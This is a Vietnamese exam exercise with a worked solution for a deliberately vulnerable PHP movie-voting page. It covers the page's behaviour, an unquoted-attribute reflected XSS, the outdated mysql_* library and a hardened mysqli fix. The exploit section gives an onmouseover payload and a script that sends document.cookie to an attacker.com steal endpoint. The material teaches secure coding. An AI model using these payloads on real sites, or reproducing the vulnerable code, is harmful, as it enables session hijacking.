# TỐT NGHIỆP 2 - BÀI TẬP 03: KHAI THÁC LỖ HỔNG XSS & SQL INJECTION (VOTE FOR MOVIE)

> **Dạng đề thi thực hành**: Phân tích mã nguồn, tìm lỗ hổng, xây dựng kịch bản khai thác và sửa lỗi an toàn.
> **Trọng số điểm thi**: ~2.7 - 3.0 điểm.
> **Nguồn bài tập**: `Tong_hop_bai_tap_tung_buoi_TN2.docx` (Bài tập 03).
> **Đối chiếu giảng viên**: Được chữa chi tiết trong video `Buổi chữa bài tập Tốt nghiệp 2 phần khai thác lỗ hổng`.

---

## 1. Đề bài và Mã nguồn gốc

Cho một trang web có mã nguồn như sau:

```php
<!DOCTYPE html> 
<html> 
<head> 
</head> 
<body> 
<div id="main"> 
<?php 
$message = ""; 
if(isset($_GET["name"]) and $_GET["name"] != "") 
{ 
    $name = $_GET["name"]; 
    $message = "<p>Hello, please vote for your favorite movie</p>"; 
    echo $message;
?> 
    <table id="table_yellow"> 
      <tr height="30" bgcolor="#ffb717" align="center"> 
         <td width="200"><b>Title</b></td> 
         <td width="80"><b>Release</b></td> 
         <td width="140"><b>Character</b></td> 
         <td width="80"><b>Genre</b></td> 
         <td width="80"><b>Vote</b></td> 
       </tr> 
<?php 
    $sql = "SELECT * FROM movies"; 
    $recordset = mysql_query($sql, $link); 
    if(!$recordset) 
    { 
?> 
    <tr height="50"> 
      <td colspan="5" width="580"><?php die("Error: " . mysql_error()); ?></td> 
    </tr>    
<?php        
    } 
    if(mysql_num_rows($recordset) != 0) 
    {    
       while($row = mysql_fetch_array($recordset))         
       { 
?> 
    <tr height="30"> 
      <td><?php echo $row["title"]; ?></td> 
      <td align="center"><?php echo $row["release_year"]; ?></td> 
      <td><?php echo $row["main_character"]; ?></td> 
      <td align="center"><?php echo $row["genre"]; ?></td> 
      <td align="center"> <a href=vote.php?movie=<?php echo $row["id"]; ?>&name=<?php echo $name;?>&action=vote>Vote</a></td> 
    </tr>         
<?php        
      }   
    }  
    mysql_close($link); 
?> 
    </table>  
<?php    
} 
else 
{ 
?> 
    <form action="" method="GET"> 
    <p>In order to vote for your favorite movie, your name must be entered:</p> 
    <input type="text" name="name"> 
    <button type="submit" name="action" value="vote">Continue</button> 
    </form> 
<?php 
} 
?> 
</div> 
</body> 
</html>
```

**Yêu cầu**:
1. Mô tả hoạt động của trang web.
2. Phân tích, tìm lỗ hổng an toàn trong mã nguồn.
3. Thực hiện kịch bản khai thác lỗ hổng an toàn đã tìm được.
4. Chỉnh sửa mã nguồn để đảm bảo an toàn cho chức năng này.

---

## 2. Lời giải chi tiết chuẩn bài thi tốt nghiệp

### 2.1. Mô tả hoạt động của trang web
- **Mục đích chức năng**: Hệ thống bình chọn (Vote) phim yêu thích dành cho người dùng.
- **Quy trình hoạt động chia làm 2 giai đoạn**:
  1. *Giai đoạn 1 (Chưa nhập tên - Nhánh `else`)*:
     - Khi người dùng truy cập trang lần đầu (chưa có tham số `name` trên URL), trang web hiển thị thông báo "In order to vote for your favorite movie, your name must be entered:".
     - Kèm theo một form HTML gồm một ô nhập tên (`name="name"`) và một nút bấm submit có giá trị `action="vote"` với nhãn **"Continue"**, phương thức gửi dữ liệu là `GET`.
  2. *Giai đoạn 2 (Đã nhập tên - Nhánh `if`)*:
     - Khi người dùng gửi tên lên (ví dụ: `?name=Alice&action=vote`), điều kiện `isset($_GET["name"]) && $_GET["name"] != ""` thỏa mãn.
     - Trang web in ra thông điệp chào mừng: `<p>Hello, please vote for your favorite movie</p>`.
     - Thực thi câu lệnh SQL: `SELECT * FROM movies` để lấy danh sách tất cả các bộ phim từ cơ sở dữ liệu.
     - Lặp qua từng dòng kết quả và hiển thị lên bảng `table_yellow` gồm 5 cột: Title (Tên phim), Release (Năm phát hành), Character (Nhân vật chính), Genre (Thể loại), và cột Vote (Bình chọn).
     - Ở mỗi dòng của cột Vote, hệ thống tạo một siêu liên kết (hyperlink `<a>`) chứa ID của bộ phim và tên người dùng để gửi tiếp sang trang bình chọn `vote.php`:
       `<a href=vote.php?movie=1&name=Alice&action=vote>Vote</a>`

---

### 2.2. Phân tích và tìm lỗ hổng an toàn
Mã nguồn chứa **2 lỗ hổng bảo mật nghiêm trọng**:

1. **Lỗ hổng 1: Reflected XSS trong thuộc tính HTML (Attribute-based Reflected XSS - CWE-79)**:
   - Dòng code gây lỗi:
     ```php
     <td align="center"> <a href=vote.php?movie=<?php echo $row["id"]; ?>&name=<?php echo $name;?>&action=vote>Vote</a></td>
     ```
   - **Lỗi cú pháp HTML nguy hiểm**: Thuộc tính `href=` hoàn toàn **không có dấu ngoặc kép `"` bao bọc** giá trị URL.
   - Biến `$name = $_GET["name"]` được nối thẳng vào thuộc tính `href` mà không qua hàm lọc ký tự `htmlspecialchars()`.
   - Vì không có dấu ngoặc kép, dấu khoảng trắng (Space) được trình duyệt hiểu là kết thúc thuộc tính `href` và bắt đầu một thuộc tính HTML mới (như sự kiện `onclick=`, `onmouseover=`).
   - Dấu `>` sẽ đóng thẻ `<a>` và mở ra thẻ `<script>` mới tùy ý.

2. **Lỗ hổng 2: SQL Injection tiềm ẩn và thư viện CSDL lỗi thời (CWE-89 & CWE-477)**:
   - Trang web sử dụng thư viện `mysql_*` cổ điển (`mysql_query`, `mysql_fetch_array`, `mysql_error`), thư viện này đã bị loại bỏ hoàn toàn từ PHP 7.0 vì không an toàn.
   - Khi người dùng bấm vào link vote, các tham số `movie` và `name` được chuyển tiếp sang `vote.php`. Nếu `vote.php` cũng sử dụng nối chuỗi trực tiếp để cập nhật bảng điểm vote, ứng dụng sẽ dính lỗ hổng SQL Injection.

---

### 2.3. Kịch bản khai thác lỗ hổng (Exploitation Scenario)

#### Kịch bản 1: Tiêm thuộc tính sự kiện chuột (Event Handler Injection)
1. **Mục tiêu**: Kích hoạt JavaScript khi người dùng di chuột qua hoặc nhấp vào chữ "Vote".
2. **Payload nhập vào ô Name**:
   ```
   Alice onmouseover=alert(document.domain)
   ```
3. **Mã HTML sinh ra trên trình duyệt**:
   ```html
   <td align="center"> <a href=vote.php?movie=1&name=Alice onmouseover=alert(document.domain)&action=vote>Vote</a></td>
   ```
4. **Cơ chế thực thi**: Trình duyệt hiểu `href=vote.php?movie=1&name=Alice`, thuộc tính thứ hai là `onmouseover="alert(document.domain)"`. Chỉ cần người dùng rê chuột qua nút "Vote", mã JavaScript lập tức được kích hoạt!

---

#### Kịch bản 2: Thoát thẻ và chèn mã độc đánh cắp phiên (Tag-breaking & Cookie Stealing)
1. **Payload nhập vào ô Name**:
   ```html
   Alice><script>new Image().src='http://attacker.com/steal.php?c='+document.cookie;</script>
   ```
2. **URL khai thác hoàn chỉnh**:
   ```
   http://target.com/index.php?name=Alice%3E%3Cscript%3Enew%20Image().src%3D%27http%3A%2F%2Fattacker.com%2Fsteal.php%3Fc%3D%27%2Bdocument.cookie%3B%3C%2Fscript%3E&action=vote
   ```
3. **Mã HTML sinh ra trên trình duyệt**:
   ```html
   <td align="center"> <a href=vote.php?movie=1&name=Alice><script>new Image().src='http://attacker.com/steal.php?c='+document.cookie;</script>&action=vote>Vote</a></td>
   ```
4. **Hậu quả**: Thẻ `<script>` được thực thi ngay khi trang tải xong mà không cần người dùng nhấp chuột. Phiên làm việc (Session Cookie) của người dùng bị gửi về máy chủ kẻ tấn công.

---

### 2.4. Chỉnh sửa mã nguồn để đảm bảo an toàn

#### Biện pháp khắc phục:
1. Nâng cấp từ thư viện `mysql_*` lên **`mysqli` (MySQL Improved)** với kết nối hướng đối tượng hoặc Prepared Statements.
2. Bao bọc toàn bộ thuộc tính HTML trong dấu ngoặc kép: `href="..."`.
3. Sử dụng **`urlencode()`** cho tham số URL và **`htmlspecialchars()`** với cờ `ENT_QUOTES` để mã hóa an toàn toàn bộ dữ liệu in ra HTML.

#### Mã nguồn sau khi sửa đổi an toàn tuyệt đối:

```php
<!DOCTYPE html> 
<html> 
<head> 
    <meta charset="UTF-8">
    <title>Vote Movie - Safe</title>
</head> 
<body> 
<div id="main"> 
<?php 
// Khởi tạo kết nối MySQLi an toàn
$link = new mysqli("localhost", "db_user", "db_password", "bWAPP");
if ($link->connect_error) {
    die("Kết nối cơ sở dữ liệu thất bại!");
}

$message = ""; 
if(isset($_GET["name"]) && trim($_GET["name"]) !== "") 
{ 
    $name = trim($_GET["name"]); 
    // Mã hóa tên an toàn khi hiển thị
    $safe_name_html = htmlspecialchars($name, ENT_QUOTES, 'UTF-8');
    echo "<p>Xin chào <b>" . $safe_name_html . "</b>, vui lòng bình chọn bộ phim yêu thích của bạn:</p>";
?> 
    <table id="table_yellow" border="1" cellpadding="5"> 
      <tr height="30" bgcolor="#ffb717" align="center"> 
         <td width="200"><b>Title</b></td> 
         <td width="80"><b>Release</b></td> 
         <td width="140"><b>Character</b></td> 
         <td width="80"><b>Genre</b></td> 
         <td width="80"><b>Vote</b></td> 
       </tr> 
<?php 
    $sql = "SELECT id, title, release_year, main_character, genre FROM movies"; 
    $result = $link->query($sql); 
    
    if(!$result) 
    { 
        // Không in lỗi MySQL chi tiết ra giao diện để tránh rò rỉ thông tin
        echo "<tr><td colspan='5'>Có lỗi xảy ra khi truy vấn dữ liệu!</td></tr>";
    } 
    else 
    {
        while($row = $result->fetch_assoc())         
        { 
            // Mã hóa tất cả các trường dữ liệu lấy từ DB ra HTML
            $movie_id = (int)$row["id"]; // Ép kiểu số nguyên
            $movie_title = htmlspecialchars($row["title"], ENT_QUOTES, 'UTF-8');
            $release_year = htmlspecialchars($row["release_year"], ENT_QUOTES, 'UTF-8');
            $main_character = htmlspecialchars($row["main_character"], ENT_QUOTES, 'UTF-8');
            $genre = htmlspecialchars($row["genre"], ENT_QUOTES, 'UTF-8');
            
            // Xây dựng link an toàn: bọc trong dấu ngoặc kép, dùng urlencode và htmlspecialchars
            $vote_url = "vote.php?movie=" . $movie_id . "&name=" . urlencode($name) . "&action=vote";
            $safe_vote_link = htmlspecialchars($vote_url, ENT_QUOTES, 'UTF-8');
?> 
    <tr height="30"> 
      <td><?php echo $movie_title; ?></td> 
      <td align="center"><?php echo $release_year; ?></td> 
      <td><?php echo $main_character; ?></td> 
      <td align="center"><?php echo $genre; ?></td> 
      <td align="center"><a href="<?php echo $safe_vote_link; ?>">Vote</a></td> 
    </tr>         
<?php        
        }   
    }  
    $link->close(); 
?> 
    </table>  
<?php    
} 
else 
{ 
?> 
    <form action="<?php echo htmlspecialchars($_SERVER["SCRIPT_NAME"], ENT_QUOTES, 'UTF-8'); ?>" method="GET"> 
    <p>In order to vote for your favorite movie, your name must be entered:</p> 
    <input type="text" name="name" required> 
    <button type="submit" name="action" value="vote">Continue</button> 
    </form> 
<?php 
} 
?> 
</div> 
</body> 
</html>
```
